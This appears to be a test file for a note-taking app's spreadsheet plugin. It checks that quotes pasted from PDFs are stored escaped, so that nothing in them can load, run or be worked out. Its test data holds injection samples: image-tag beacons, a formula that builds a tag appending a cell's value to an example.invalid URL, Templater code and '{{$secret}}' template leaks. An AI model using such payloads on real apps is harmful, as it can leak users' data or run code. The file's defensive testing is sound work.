import { describe, expect, test } from 'bun:test'
import { Window } from 'happy-dom'
import { isSpreadsheetHtml, readSpreadsheetTable, styledTableMarkdown } from '../formatting/spreadsheet-table'
import { escapeTableCell, parseTsv, type HtmlParser } from './clipboard'
import type { SheetSession } from './session.svelte'
import { parseCell, parseRange } from './address'
import { copySelection, pasteData } from './commands'
import { cellAt, clearRanges, pasteBlock, setInput, setStyle } from './edit'
import { autoCompletion, columnEntries } from './autocomplete'
import { fillRange } from './fill'
import { applySplit, columnSplitTexts, planSplit } from './split-text'
import { enteredInput } from './typed-entry'
import { footnote } from '../pdf/core/source'
import { spreadsheetWith } from './engine/workbook-fixture'
import { escapeQuoted } from '../pdf/core/markdown-escape'
import { cellDrawnAsMarkdown, shownText } from './display'
import { Workbook, type ExternalResolver } from './engine/workbook'
import { newSheetNote, parseSheet, readSheetNote, serializeSheet, sheetBlock, valuesSection } from './format'
import { mergeSheets } from './merge'
import { sheetValuesSection, writeSheetWithValues } from './note-values'
import { sheetReading, spreadsheetToMarkdown } from './table-convert'
import { chartDefinitionOf, isSheetPdfPart, type Spreadsheet } from './model'
import { quoteSourceOf, sheetPdfPaste, withPdfPart, withQuoteCell } from './pdf-parts'
import { quoteWords } from './quote-words'
import { readLiteral, splitInput } from './engine/input'
import { withRewrittenRanges } from './relocate'
import { insertLines } from './structure'

const region = '![[Paper.pdf#page=3&rect=72,300,410,460]]'
const quote = '> [!quote]\n> Energy is conserved\n> in every closed system.\n> — [[Physics.pdf#page=3&id=q7|Halliday, p. 3]]'
const fixedId = () => 0.5
const at = (cell: string) => parseCell(cell)!

describe('what pasting PDF things into a sheet makes', () => {
	test('a region or page embed floats as a PDF part; a quote callout becomes a quote cell', () => {
		expect(sheetPdfPaste(region)).toEqual({ kind: 'part', link: '[[Paper.pdf#page=3&rect=72,300,410,460]]', width: 451, height: 213 })
		expect(sheetPdfPaste(quote)).toEqual({ kind: 'quote', text: 'Energy is conserved in every closed system.', source: '[[Physics.pdf#page=3&id=q7|Halliday, p. 3]]' })
		expect(sheetPdfPaste('a\tb\nc\td')).toBeNull()
		expect(sheetPdfPaste('![[Budget#Spending]]')).toBeNull()
	})

	test('a quote’s words go in their stored form: every risky character a reference; a callout written by hand too', () => {
		const copied = (words: string) => `> [!quote]\n> ${words}\n> — [[Physics.pdf#page=3&id=q7|Halliday, p. 3]]`
		expect(sheetPdfPaste(copied('costs \\$5 \\[sic\\] as in [12]'))).toMatchObject({ text: 'costs &#36;5 &#91;sic&#93; as in &#91;12&#93;' })
		expect(sheetPdfPaste(copied('see <img src=x> here'))).toMatchObject({ text: 'see &lt;img src&#61;x> here' })
		expect(sheetPdfPaste(copied('=1+1'))).toMatchObject({ text: '&#61;1+1' })
		expect(sheetPdfPaste(copied('a {b} c'))).toMatchObject({ text: 'a &#8204;&#123;&#8204;b} c' })
		// Only a number or a date goes behind a `'`.
		expect(sheetPdfPaste(copied('1990'))).toMatchObject({ text: "'1990" })
	})

	test('what *Copy as footnote* wrote is a quote cell too, its source the footnote’s link', () => {
		const note = footnote({ text: escapeQuoted('Energy <b>is</b> conserved'), link: 'Physics.pdf#page=3', label: 'Halliday, p. 3', key: 'halliday-3' }, '')
		expect(sheetPdfPaste(`${note.inline}\n\n${note.definition}`)).toEqual({ kind: 'quote', text: 'Energy &lt;b>is&lt;/b> conserved', source: '[[Physics.pdf#page=3|Halliday, p. 3]]' })
	})
})

/**
 * The tags a line of Markdown opens as raw HTML, read as CommonMark (and Obsidian) read them: a `<` starting a
 * tag, unless an odd run of backslashes escapes it, but for `<br>`, a table cell's line break. Nothing is rendered.
 */
const liveTags = (markdown: string) =>
	[...markdown.matchAll(/(?<!\\)((?:\\\\)*)<([A-Za-z/!?%][^\s>]*)/g)].map((m) => m[2]).filter((tag) => !/^br\/?$/i.test(tag))

/** Named character references: the ones a quote's stored form writes, and every one that reads as a bracket, brace, sign or quote. */
const named: Record<string, string> = {
	lt: '<', LT: '<', gt: '>', GT: '>', amp: '&', AMP: '&', quot: '"', QUOT: '"', apos: "'",
	lbrace: '{', lcub: '{', rbrace: '}', rcub: '}', lsqb: '[', lbrack: '[', rsqb: ']', rbrack: ']',
	excl: '!', percnt: '%', dollar: '$', equals: '=', grave: '`', DiacriticalGrave: '`', tilde: '~', bsol: '\\', num: '#', vert: '|', verbar: '|', VerticalLine: '|'
}

/**
 * Markdown as the text a reader sees, in one pass as CommonMark reads it: a backslash escape read away, a
 * character reference decoded; the zero-width non-joiners kept.
 */
const rendered = (markdown: string) =>
	markdown.replace(/\\([!-/:-@[-`{-~])|&([A-Za-z]+);|&#(\d{1,7});|&#[xX]([\da-fA-F]{1,6});/g, (found: string, escaped?: string, name?: string, code?: string, hex?: string) =>
		escaped ?? (name ? (named[name] ?? found) : codePoint(code ? Number(code) : Number.parseInt(hex ?? '', 16)))
	)

/** A decoded reference's character, as CommonMark reads one: a code point past Unicode, or a zero one, is U+FFFD. */
const codePoint = (value: number) => String.fromCodePoint(value > 0 && value <= 0x10ffff ? value : 0xfffd)

/** As `rendered`, the zero-width non-joiners dropped too: the words a reader reads. */
const readAway = (markdown: string) => rendered(markdown).replaceAll('\u200c', '')

/** Words as *Copy quote* puts them in a callout: escaped (`escapeQuoted`), with the source line after them. */
const copiedQuote = (words: string) =>
	`> [!quote]\n${escapeQuoted(words).split('\n').map((line) => (line ? `> ${line}` : '>')).join('\n')}\n> — [[Physics.pdf#page=3&id=q7|Halliday, p. 3]]`

/** The reviews' hostile words. Every URL is `example.invalid`; nothing is fetched. */
const hostile = {
	beacon: 'Results <img src="https://example.invalid/VERIFY-plainmark.png"> shown',
	formula: '=CHAR(60)&"img src=https://example.invalid/q.png?d="&B1&">"',
	'bold formula': '**=CHAR(60)&"img src=https://example.invalid/b.png>"**',
	'named cell': '$x =CHAR(60)&"img src=https://example.invalid/n.png>"',
	'named cell over a break': '$x\n\n=CHAR(60)&"img src=https://example.invalid/nl.png>"',
	'Templater by formula': '="<"&"%* /* VERIFY-escwords */ %>"',
	calculation: '2 + 3 =',
	template: 'As shown {{=CHAR(60)&"img src=https://example.invalid/r.png>"}} in Fig. 2',
	variable: 'pay {{$a = "https://example.invalid/t.png"}} {{$a|64}} now',
	entities: 'shown &#123;&#123;$secret}} and &lbrace;{$secret}}',
	templater: 'See <%* /* VERIFY-plainmark-templater */ %> and <% tp.date.now() %> here',
	'closing tag and instruction': 'ends </div> then <?php x <!-- c -->',
	'image and code': 'see ![](https://example.invalid/t.png) and `$= dv.x` | piped %% hidden ~~~js',
	'mark tag': 'a <o-1>styled</o-1> and <oc-t1>anchored</oc-t1> word',
	backslashes: 'C:\\$Recycle.Bin and \\\\nas\\share and \\<b>'
}

/** A sheet with quotes pasted as a real paste makes them (by address), and other cells. */
function quotesSheet(quotes: Record<string, string>, cells: Record<string, string> = {}): Spreadsheet {
	let sheet = spreadsheetWith(cells)
	for (const [address, words] of Object.entries(quotes)) {
		const pasted = sheetPdfPaste(copiedQuote(words))
		if (pasted?.kind !== 'quote') throw new Error('a quote cell')
		sheet = withQuoteCell(sheet, 's1', at(address), pasted)
	}
	return sheet
}

/** A sheet with a quote of `words` in A1, and other cells. */
const quoteSheet = (words: string, cells: Record<string, string> = {}) => quotesSheet({ A1: words }, cells)

/**
 * Everything a sheet writes or draws, read as Markdown (nothing rendered): its values section, the note *Move to its
 * own spreadsheet note* makes, *Turn into Markdown table* and every grid cell drawn as Markdown. None may hold a
 * live tag or show a `{{`, no note source a `<%`, and no cell holding a quote's words may be a formula.
 */
function exposure(spreadsheet: Spreadsheet) {
	const workbook = new Workbook(spreadsheet)
	const section = sheetValuesSection(spreadsheet, workbook)
	const rows = section.split('\n').filter((line) => line.startsWith('|'))
	const moved = writeSheetWithValues(newSheetNote(), spreadsheet, workbook)
	const table = spreadsheetToMarkdown(spreadsheet, sheetReading(spreadsheet, workbook))
	const grid: string[] = []
	for (const cell of spreadsheet.cells) {
		const { row, col } = at(cell.cell)
		const value = workbook.value('s1', row, col)
		if (cellDrawnAsMarkdown(workbook, 's1', row, col, cell, value, shownText(cell.input, value, undefined))) grid.push(String(value))
	}
	const markdown = [...rows, table, ...grid]
	return {
		live: markdown.flatMap(liveTags),
		braces: markdown.some((text) => rendered(text).includes('{{')),
		templater: [section, moved, table].some((text) => text.includes('<%'))
	}
}

const safe = { live: [], braces: false, templater: false }

describe('a quote pasted into a sheet is stored safe: nothing in it can load, run or work out', () => {
	for (const [kind, words] of Object.entries(hostile)) {
		test(`${kind}: a literal, nothing live, and the grid and the values section read as the words`, () => {
			const sheet = quoteSheet(words, { B1: 'secret' })
			const workbook = new Workbook(sheet)
			const value = String(workbook.value('s1', 0, 0))
			expect(readAway(value)).toBe(words.replace(/(?<!\n)\n(?!\n)/g, ' '))
			expect(exposure(sheet)).toEqual(safe)
			const row = sheetValuesSection(sheet, workbook).split('\n').find((line) => line.startsWith('| 1 |'))!
			expect(readAway(row.slice('| 1 | '.length, row.lastIndexOf(' | secret |'))).replaceAll('<br>', '\n')).toBe(words.replace(/(?<!\n)\n(?!\n)/g, ' '))
		})
	}

	test('a formula over it, by reference, name, range or template, is safe too', () => {
		const formulas = { B1: '=A1', C1: '=UPPER(A1)', D1: '=TEXTJOIN(" ",TRUE,A1:A2)', E1: '=INDIRECT("A1")', F1: '$quoted =A1', G1: '=$quoted', H1: 'See {{=A1}} here' }
		for (const words of Object.values(hostile)) expect({ words, ...exposure(quoteSheet(words, formulas)) }).toEqual({ words, ...safe })
	})

	test('joining quotes builds nothing at the seam: &, TEXTJOIN, JOIN, REPT', () => {
		const quotes = { A1: 'Results <', A2: 'img src="https://example.invalid/join.png"> shown', A3: 'see <', A4: '%* /* VERIFY-escwords-join */ %>', A5: 'img src=https://example.invalid/rept.png> <', A6: '~~', A7: '~js', A8: 'a &', A9: '#123;&#123;$s}}' }
		const joins = { B1: '=A1&A2', B2: '=TEXTJOIN("",TRUE,A1:A2)', B3: '=JOIN("",A1:A2)', B4: '=A3&A4', B5: '=REPT(A5,2)', B6: '=A6&A7', B7: '=A8&A9', B8: '="<"&A4' }
		expect(exposure(quotesSheet(quotes, joins))).toEqual(safe)
	})

	test('removing line breaks, spaces or zero-width spaces inside one quote builds nothing', () => {
		const quotes = {
			A1: 'Figure 3 shows it !\n\n[12]\n\n(https://example.invalid/img.png) as reported',
			A2: 'Results in Table <\n\n%* /* VERIFY-storedform-tp */ %> follow',
			A3: 'code < %* /* VERIFY-storedform-sp */ %> end',
			A4: 'a <\u200b%* /* VERIFY-storedform-zw */ %> b',
			A5: 'x {\n\n{$secret}} y',
			A6: 'see\n\n`$= dv.x` and ~\n\n~~js'
		}
		const formulas: Record<string, string> = {}
		for (const [row] of Object.keys(quotes).entries()) {
			formulas[`B${row + 1}`] = `=SUBSTITUTE(A${row + 1},CHAR(10),"")`
			formulas[`C${row + 1}`] = `=REGEXREPLACE(A${row + 1},"\\s+","")`
			formulas[`D${row + 1}`] = `=SUBSTITUTE(A${row + 1}," ","")`
			formulas[`E${row + 1}`] = `=SUBSTITUTE(A${row + 1},UNICHAR(8203),"")`
		}
		const sheet = quotesSheet(quotes, formulas)
		// (Premise: the formulas really did take the breaks out.)
		expect(String(new Workbook(sheet).value('s1', 0, 1))).not.toContain('\n')
		expect(exposure(sheet)).toEqual(safe)
	})

	test('a stock “remove non-ASCII” formula builds nothing: the non-joiners are references too', () => {
		const quotes = { A1: 'x {{$secret}} y and {{=CHAR(60)&"img src=https://example.invalid/na.png>"}}', A2: 'a ~={red}b=~ c and { {$x}}' }
		const formulas: Record<string, string> = {}
		for (const row of [1, 2]) {
			formulas[`B${row}`] = `=REGEXREPLACE(A${row},"[^ -~]","")`
			formulas[`C${row}`] = `=REGEXREPLACE(A${row},"[^\\x00-\\x7F]","")`
			formulas[`D${row}`] = `=SUBSTITUTE(SUBSTITUTE(A${row}," ",""),UNICHAR(8204),"")`
		}
		const sheet = quotesSheet(quotes, formulas)
		expect(quoteWords('{')).toBe('&#8204;&#123;&#8204;')
		// (Premise: the words hold nothing outside ASCII for the formulas to take.)
		expect(/[^\x00-\x7F]/.test(cellAt(sheet, 's1', at('A1'))!.input!)).toBe(false)
		expect(exposure(sheet)).toEqual(safe)
	})

	test('a lone carriage return in a hand-written callout is a line break in the stored words', () => {
		const pasted = sheetPdfPaste('> [!quote]\n> one\rtwo <b>x</b>\n> — [[Physics.pdf#page=3|Halliday, p. 3]]')
		expect(pasted?.kind === 'quote' && pasted.text).toBe(quoteWords('one\ntwo <b>x</b>'))
	})

	test('50,000 cuts and deletions of stored words through the values section: nothing acts', () => {
		const next = seeded(20261213)
		const alphabet = [...'<%!~&={}`[]$\\#\'"*_|>/ ab\n\u200b\u200c']
		const pool = [...Object.values(hostile), ...Array.from({ length: 200 }, () => Array.from({ length: 4 + Math.floor(next() * 20) }, () => alphabet[Math.floor(next() * alphabet.length)]).join(''))]
		const found: { words: string; result: string; why: string }[] = []
		for (let n = 0; n < 50_000; n++) {
			const words = pool[Math.floor(next() * pool.length)]
			const stored = quoteWords(words)
			const at = Math.floor(next() * (stored.length + 1))
			const length = Math.floor(next() * (stored.length - at + 1))
			const kind = n % 5
			// MID, RIGHT, SUBSTITUTE of one character, a deleted span, or everything outside ASCII taken out.
			const char = stored[at] ?? ' '
			const nonAscii = /[^\x00-\x7F]/g
			const results = [stored.slice(at, at + length), stored.slice(at), stored.replaceAll(char, ''), stored.slice(0, at) + stored.slice(at + length), stored.replace(nonAscii, '')]
			const removals = [stored.slice(0, at) + stored.slice(at + length), stored.slice(0, at), char, stored.slice(at, at + length), (stored.match(nonAscii) ?? []).join('')]
			const [result, removed] = [results[kind], removals[kind]]
			const cell = escapeTableCell(result)
			const why = liveTags(cell).length
				? 'tag'
				: /<%|<!--|%%|!\[|`|~~~|\{\{/.test(cell.replace(/\\./g, ''))
					? 'opener in source'
					: // (Rendered, only a `{{` can act: Reading view works it out. Taking a referenced non-joiner out from beside a
						// brace is the one way to make one, and the formula that does it is the person's own; measured, 2 of
						// these 50,000 do, all that way.)
						rendered(cell).includes('{{') && !removed.includes('8204')
						? 'braces'
						: ''
			if (why) found.push({ words, result, why })
		}
		expect(found.slice(0, 5)).toEqual([])
	})

	test('every character the decision names is stored as a reference, and a `#` never makes a tag', () => {
		for (const char of '<%!~&={`[]$\\#') {
			const bare = quoteWords(`a ${char} b`).replaceAll(/&#?\w+;/g, '')
			expect({ char, raw: bare.includes(char) }).toEqual({ char, raw: false })
		}
		const sheet = quoteSheet('see #secret and #tag/nested')
		expect(sheetValuesSection(sheet, new Workbook(sheet)).match(/(?:^|\s)#[^\s#|]/gm)).toBeNull()
	})

	test("words that start with a `'` keep it: the cell shows it, and does not take it as keep-as-text", () => {
		const words = "'Tis the season, the author wrote"
		expect(readAway(String(new Workbook(quoteSheet(words)).value('s1', 0, 0)))).toBe(words)
		// (A copy of a cell reading such words from another note carries them stored, with no `quoteInput` after.)
		const risky = "'Tis <b>so</b>, the author wrote"
		const outside: ExternalResolver = { variable: (name) => (name === 'said' ? risky : undefined), reference: () => null }
		const copied = copySelection(sheetSession(spreadsheetWith({ A1: '=$said' }), 'A1', outside) as unknown as SheetSession, false)
		const into = sheetSession(spreadsheetWith({}), 'A1')
		pasteData(into as unknown as SheetSession, { text: copied.text, html: null }, 'all')
		expect(readAway(String(new Workbook(into.spreadsheet).value('s1', 0, 0)))).toBe(risky)
	})

	test('a quote cell kept as text by a `\'` (a number, a date) is drawn as written', () => {
		const sheet = quoteSheet('1990')
		const cell = cellAt(sheet, 's1', at('A1'))!
		const value = new Workbook(sheet).value('s1', 0, 0)
		expect(cell.input).toBe("'1990")
		expect(cellDrawnAsMarkdown(new Workbook(sheet), 's1', 0, 0, cell, value, shownText(cell.input, value, undefined))).toBe(false)
	})

	test('the block, and the note it moves to, read back the same words', () => {
		const sheet = { ...quoteSheet(hostile.templater), broken: ['{"future": "<% x %>", "sheet"'] }
		expect(sheetBlock(sheet).includes('<%')).toBe(false)
		const moved = writeSheetWithValues(newSheetNote(), sheet, new Workbook(sheet))
		expect(cellAt(readSheetNote(moved).spreadsheet, 's1', at('A1'))?.input).toBe(cellAt(sheet, 's1', at('A1'))?.input)
		expect(parseSheet(serializeSheet(sheet)).cells).toEqual(sheet.cells)
	})

	test('the grid draws a quote cell as Markdown, so it shows the words as the PDF has them', () => {
		const sheet = quoteSheet('costs $5 [sic] in C:\\dir')
		const cell = cellAt(sheet, 's1', at('A1'))!
		const value = new Workbook(sheet).value('s1', 0, 0)
		expect(cell.input).toBe('costs &#36;5 &#91;sic&#93; in C:&#92;dir')
		expect(cellDrawnAsMarkdown(new Workbook(sheet), 's1', 0, 0, cell, value, shownText(cell.input, value, undefined))).toBe(true)
		expect(readAway(String(value))).toBe('costs $5 [sic] in C:\\dir')
	})
})

describe("a person's own `'` cells render exactly as on next", () => {
	// Next (be1c61a) writes a `'` cell's shown text through `escapeTableCell`, so a link stays a link (a backlink)
	// and a tag a tag; a formula over one is drawn as Markdown.
	const sheet = spreadsheetWith({ A1: "'[[Note]]", B1: "'#tag", C1: '=A1', D1: '=B1' })
	const workbook = new Workbook(sheet)
	const drawn = (address: string) => {
		const { row, col } = at(address)
		const input = cellAt(sheet, 's1', at(address))?.input
		const value = workbook.value('s1', row, col)
		return cellDrawnAsMarkdown(workbook, 's1', row, col, { input }, value, shownText(input, value, undefined))
	}

	test('the values section writes the link and the tag as Markdown, unescaped', () => {
		expect(sheetValuesSection(sheet, workbook)).toContain('| 1 | [[Note]] | #tag | [[Note]] | #tag |')
	})

	test('turned into a Markdown table, they are Markdown too', () => {
		expect(spreadsheetToMarkdown(sheet, sheetReading(sheet, workbook)).split('\n')[0]).toBe('| [[Note]] | #tag | [[Note]] | #tag |')
	})

	test("the grid draws a formula over them as Markdown, and the `'` cells as written", () => {
		expect(['A1', 'B1', 'C1', 'D1'].map(drawn)).toEqual([false, false, true, true])
	})
})

/**
 * A stand-in for the grid's session over a spreadsheet, enough for `copySelection` and `pasteData`: each change
 * recalculates its workbook, as the session does.
 * @param selected - the selection (what is copied, or where a paste goes)
 * @param external - what the sheet reads from other notes
 */
function sheetSession(spreadsheet: Spreadsheet, selected: string, external?: ExternalResolver) {
	return {
		sheetId: 's1',
		spreadsheet,
		workbook: new Workbook(spreadsheet, external),
		copied: null as unknown,
		host: {},
		selected,
		get sheet() {
			return this.spreadsheet.sheets[0]
		},
		get range() {
			return parseRange(this.selected)!
		},
		targetRanges() {
			return [this.range]
		},
		filterHidden: () => new Set<number>(),
		cellAt(row: number, col: number) {
			return cellAt(this.spreadsheet, 's1', { row, col })
		},
		value(row: number, col: number) {
			return this.workbook.value('s1', row, col)
		},
		shown(row: number, col: number) {
			return String(this.workbook.value('s1', row, col) ?? '')
		},
		apply(change: (s: Spreadsheet) => Spreadsheet) {
			this.spreadsheet = change(this.spreadsheet)
			this.workbook = new Workbook(this.spreadsheet, external)
			return true
		}
	}
}

describe('every way a quote’s words are copied keeps them safe', () => {
	const htmlParser = new new Window().DOMParser() as unknown as DOMParser
	const words = hostile.beacon
	const asSession = (session: ReturnType<typeof sheetSession>) => session as unknown as SheetSession

	test('Paste values in the same sheet, of the quote and of a formula over it', () => {
		for (const words of Object.values(hostile)) {
			const session = sheetSession(quoteSheet(words, { B1: '=A1' }), 'A1:B1')
			const { text } = copySelection(asSession(session), false)
			session.selected = 'A3'
			pasteData(asSession(session), { text, html: null }, 'values')
			expect({ words, ...exposure(session.spreadsheet) }).toEqual({ words, ...safe })
		}
	})

	test('every quote pasted into another sheet, everything or values only, with or without the HTML, stays a literal', () => {
		for (const words of Object.values(hostile)) {
			const from = sheetSession(quoteSheet(words, { B1: '3' }), 'A1:B1')
			const copied = copySelection(asSession(from), false)
			for (const [mode, html] of [['all', copied.html], ['values', copied.html], ['all', null], ['values', null]] as const) {
				const into = sheetSession(spreadsheetWith({ C2: '**old**' }), 'C2')
				pasteData(asSession(into), { text: copied.text, html }, mode, htmlParser)
				const input = cellAt(into.spreadsheet, 's1', at('C2'))?.input ?? ''
				const kind = { words, mode, html: !!html }
				expect({ ...kind, literal: splitInput(input).kind }).toEqual({ ...kind, literal: 'literal' })
				expect({ ...kind, ...exposure(into.spreadsheet) }).toEqual({ ...kind, ...safe })
			}
		}
	})

	test('copying and pasting in the same sheet, and filling it down', () => {
		const session = sheetSession(quoteSheet(words), 'A1')
		const { text } = copySelection(asSession(session), false)
		session.selected = 'C5'
		pasteData(asSession(session), { text, html: null })
		expect(exposure(session.spreadsheet)).toEqual(safe)
		expect(exposure(fillRange(quoteSheet(words), 's1', parseRange('A1')!, parseRange('A1:A3')!, { mode: 'copy' }))).toEqual(safe)
	})

	test('splitting it into columns', () => {
		const sheet = quoteSheet(words)
		const text = String(new Workbook(sheet).value('s1', 0, 0))
		expect(exposure(applySplit(sheet, 's1', 0, planSplit(new Map([[0, text]]), 0, ' ', () => false)))).toEqual(safe)
		// Split as *Split text to columns* does: the words it shows, at any separator, each part stored as a quote's.
		const reader = { filterHidden: () => new Set<number>(), cellAt: (row: number, col: number) => cellAt(sheet, 's1', { row, col }), shown: () => '' }
		const { texts, quotes } = columnSplitTexts(reader, 0, parseRange('A1')!)
		expect([texts.get(0), [...quotes]]).toEqual([words, [0]])
		for (const separator of [' ', ';', ',', '<', '&', '#']) {
			const split = applySplit(sheet, 's1', 0, planSplit(texts, 0, separator, () => false, quotes))
			expect({ separator, ...exposure(split) }).toEqual({ separator, ...safe })
		}
	})

	test('AutoComplete under it saves the entry’s input, stored safe', () => {
		const sheet = quoteSheet(words, { A2: 'Quotes' })
		const workbook = new Workbook(sheet)
		const read = (row: number, col: number) => {
			const input = cellAt(sheet, 's1', { row, col })?.input
			const value = workbook.value('s1', row, col)
			return input ? { text: String(value), input } : undefined
		}
		const entry = autoCompletion('Res', columnEntries(read, at('A3'), 100))!
		const saved = enteredInput({ text: entry.text, original: null, completion: { text: entry.text, entry: entry.input } }, undefined).text
		expect(exposure(setInput(sheet, 's1', at('A3'), saved))).toEqual(safe)
	})

	test('*Copy quote* and *Copy as footnote* pasted as values (Ctrl/Cmd+Shift+V) or as text', () => {
		const note = footnote({ text: escapeQuoted(words), link: 'Physics.pdf#page=3', label: 'Halliday, p. 3', key: 'halliday-3' }, '')
		for (const text of [copiedQuote(words), `${note.inline}\n\n${note.definition}`]) {
			for (const mode of ['all', 'values'] as const) {
				const session = sheetSession(spreadsheetWith({}), 'A1')
				pasteData(asSession(session), { text, html: null }, mode)
				expect(readAway(cellAt(session.spreadsheet, 's1', at('A1'))?.input ?? '')).toBe(words)
				expect({ text, mode, ...exposure(session.spreadsheet) }).toEqual({ text, mode, ...safe })
			}
		}
	})

	test('copied alone and pasted into a note: the copy says it holds a quote, so it is Oxidian’s table', () => {
		const session = sheetSession(quoteSheet(words), 'A1')
		const { html } = copySelection(asSession(session), false)
		// (Alone, the quote has no style or number: \`data-oxidian-sheet\` is all that makes it spreadsheet HTML.)
		expect([html.includes('data-oxidian-cell'), isSpreadsheetHtml(html)]).toEqual([false, true])
		const table = readSpreadsheetTable(html, htmlParser as unknown as HtmlParser)!
		expect(table.rows[0][0].quote).toBe(true)
		const markdown = styledTableMarkdown(table, () => ['', ''])
		expect({ live: liveTags(markdown), braces: rendered(markdown).includes('{{'), words: readAway(markdown).includes(words) }).toEqual({ live: [], braces: false, words: true })
	})

	test('a copy without a quote cell is written as before: no sheet or quote marker', () => {
		const session = sheetSession(spreadsheetWith({ A1: "'\\<b>own\\</b>", B1: '=A1' }), 'A1:B1')
		const { html } = copySelection(asSession(session), false)
		expect([html.includes('data-oxidian-sheet'), html.includes('data-oxidian-quote')]).toEqual([false, false])
	})

	test('a cell reading risky text from another note is copied, and pasted as values, stored safe', () => {
		const outside: ExternalResolver = { variable: (name) => (name === 'said' ? words : undefined), reference: () => null }
		const session = sheetSession(spreadsheetWith({ A1: '=$said' }), 'A1', outside)
		const copied = copySelection(asSession(session), false)
		const [[copiedCell]] = parseTsv(copied.text)
		expect([readAway(copiedCell), liveTags(copiedCell)]).toEqual([words, []])
		session.selected = 'B2'
		pasteData(asSession(session), copied, 'values')
		const into = sheetSession(spreadsheetWith({}), 'A1')
		pasteData(asSession(into), copied, 'all', htmlParser)
		for (const sheet of [session.spreadsheet, into.spreadsheet]) {
			const pasted = sheet.cells.find((cell) => cell.cell !== 'A1' || cell.input !== '=$said')!
			expect(readAway(pasted.input!)).toBe(words)
			expect(exposure(sheet)).toEqual(safe)
		}
	})

	test('a sync merge of two edits to it', () => {
		const base = setStyle(quoteSheet(words), 's1', [parseRange('A1')!], { bold: true })
		const typo = setInput(base, 's1', at('A1'), `${cellAt(base, 's1', at('A1'))?.input}!`)
		const cleared = clearRanges(base, 's1', [parseRange('A1')!], 'contents')
		const typedOver = setInput(base, 's1', at('A1'), 'my own words')
		for (const theirs of [cleared, typedOver]) {
			expect(exposure(mergeSheets(base, typo, theirs).spreadsheet)).toEqual(safe)
			expect(exposure(mergeSheets(base, theirs, typo).spreadsheet)).toEqual(safe)
		}
	})
})

describe('a sheet an older build wrote: its quote cells are brought into the stored form as it is read', () => {
	/**
	 * A block line as older builds wrote a quote cell: its words unescaped behind a `'` (with a later build's mark),
	 * or escaped by `escapeQuoted` alone, with its source; made bold or italic round the `'`, too.
	 */
	const oldLine = (input: string, mark: boolean) =>
		JSON.stringify({ sheet: 's1', cell: 'A1', input, source: '[[Physics.pdf#page=3|Halliday, p. 3]]', ...(mark ? { plain: true } : {}) })
	const blockOf = (line: string) => `${serializeSheet(spreadsheetWith({}))}\n${line}`
	/** Each form an older build wrote, and the emphasis it put round the words, which stays. */
	/** Words escaped as the build before the stored form wrote them: `escapeQuoted`, behind a `'` where the sheet would read them as something else. */
	const escapedForm = (words: string) => {
		const escaped = escapeQuoted(words)
		return splitInput(escaped).kind === 'literal' && readLiteral(escaped).value === escaped ? escaped : `'${escaped}`
	}
	const forms: Record<string, [(words: string) => string, string]> = {
		unescaped: [(words) => `'${words}`, ''],
		'escaped alone': [escapedForm, ''],
		'bold round the quote mark': [(words) => `**'${words}**`, '**'],
		'italic round escaped words': [(words) => `*${escapedForm(words)}*`, '*']
	}

	for (const [form, [write, emphasis]] of Object.entries(forms)) {
		for (const mark of [false, true]) {
			test(`${form}, ${mark ? 'with' : 'without'} the old mark: nothing live, the words as they were, and read again it is the same`, () => {
				for (const words of Object.values(hostile)) {
					const sheet = parseSheet(blockOf(oldLine(write(words), mark)))
					const cell = cellAt(sheet, 's1', at('A1'))!
					expect('plain' in cell).toBe(false)
					// (The old mark says the cell is a quote, whatever its words: it keeps its source.)
					if (mark) expect({ form, words, source: cell.source }).toEqual({ form, words, source: '[[Physics.pdf#page=3|Halliday, p. 3]]' })
					const inner = cell.input!.slice(emphasis.length, cell.input!.length - emphasis.length)
					expect({ form, words: readAway(inner.replace(/^'/, '')) }).toEqual({ form, words })
					expect({ form, words, ...exposure(sheet) }).toEqual({ form, words, ...safe })
					expect(parseSheet(serializeSheet(sheet)).cells).toEqual(sheet.cells)
				}
			})
		}
	}

	test('a cell with only the old mark (its words pasted as values by such a build) is stored safe too', () => {
		const line = JSON.stringify({ sheet: 's1', cell: 'B2', input: `'${hostile.beacon}`, plain: true })
		const sheet = parseSheet(blockOf(line))
		expect(readAway(cellAt(sheet, 's1', at('B2'))!.input!)).toBe(hostile.beacon)
		expect(exposure(sheet)).toEqual(safe)
	})

	test('a cell keeping a `source` with an input that is no quote keeps its input exactly, and loses its `source`', () => {
		// (A number, a formula, a named cell, a template, a date; and text behind a `'` with nothing in it that
		// acts and no older escape: what a device or a merge wrote over a quote.)
		for (const input of ['42', '=SUM(B1:B3)', '$total = 5', '=B1', '{{=1+1}}', '2026-12-13', "'=A1", "'$5", "'C:\\temp", "'50% off"]) {
			const line = JSON.stringify({ sheet: 's1', cell: 'A1', input, source: '[[Physics.pdf#page=3|Halliday, p. 3]]' })
			expect(cellAt(parseSheet(blockOf(line)), 's1', at('A1'))).toEqual({ sheet: 's1', cell: 'A1', input })
		}
	})

	test('text the escaped-words builds wrote with a bare `&`, `!`, `%`, `<`, `=` or `~` stays a quote cell', () => {
		for (const words of ['Tom & Jerry', 'Wow! Great results', '50% off now', 'a < b in all cases', 'x = 1 here', '~5 kg each', '50% off!']) {
			for (const write of [escapedForm, (w: string) => w]) {
				const sheet = parseSheet(blockOf(oldLine(write(words), false)))
				const cell = cellAt(sheet, 's1', at('A1'))!
				expect({ words, source: cell.source, shown: readAway(cell.input!) }).toEqual({ words, source: '[[Physics.pdf#page=3|Halliday, p. 3]]', shown: words })
				expect(parseSheet(serializeSheet(sheet)).cells).toEqual(sheet.cells)
			}
		}
	})

	test('quote cells the old escaper wrote (backslashes) and the new one writes (references) are read alike', () => {
		const forms = [
			['Results \\<img src="https://example.invalid/old.png"> shown', 'Results <img src="https://example.invalid/old.png"> shown'],
			['see \\!\\[\\](https://example.invalid/old.png) and \\{\\{$secret}}', 'see ![](https://example.invalid/old.png) and {{$secret}}'],
			[escapeQuoted('Results <img src="https://example.invalid/new.png"> shown, 50%% off! ![](x) {{$s}}'), 'Results <img src="https://example.invalid/new.png"> shown, 50%% off! ![](x) {{$s}}']
		]
		for (const [input, words] of forms) {
			const sheet = parseSheet(blockOf(oldLine(input, false)))
			const cell = cellAt(sheet, 's1', at('A1'))!
			expect({ input, source: cell.source, shown: readAway(cell.input!) }).toEqual({ input, source: '[[Physics.pdf#page=3|Halliday, p. 3]]', shown: words })
			expect({ input, ...exposure(sheet) }).toEqual({ input, ...safe })
		}
	})

	test('the first builds’ quote cells (raw words, or `&lt;` for a tag) are stored safe and keep their source', () => {
		const first = [
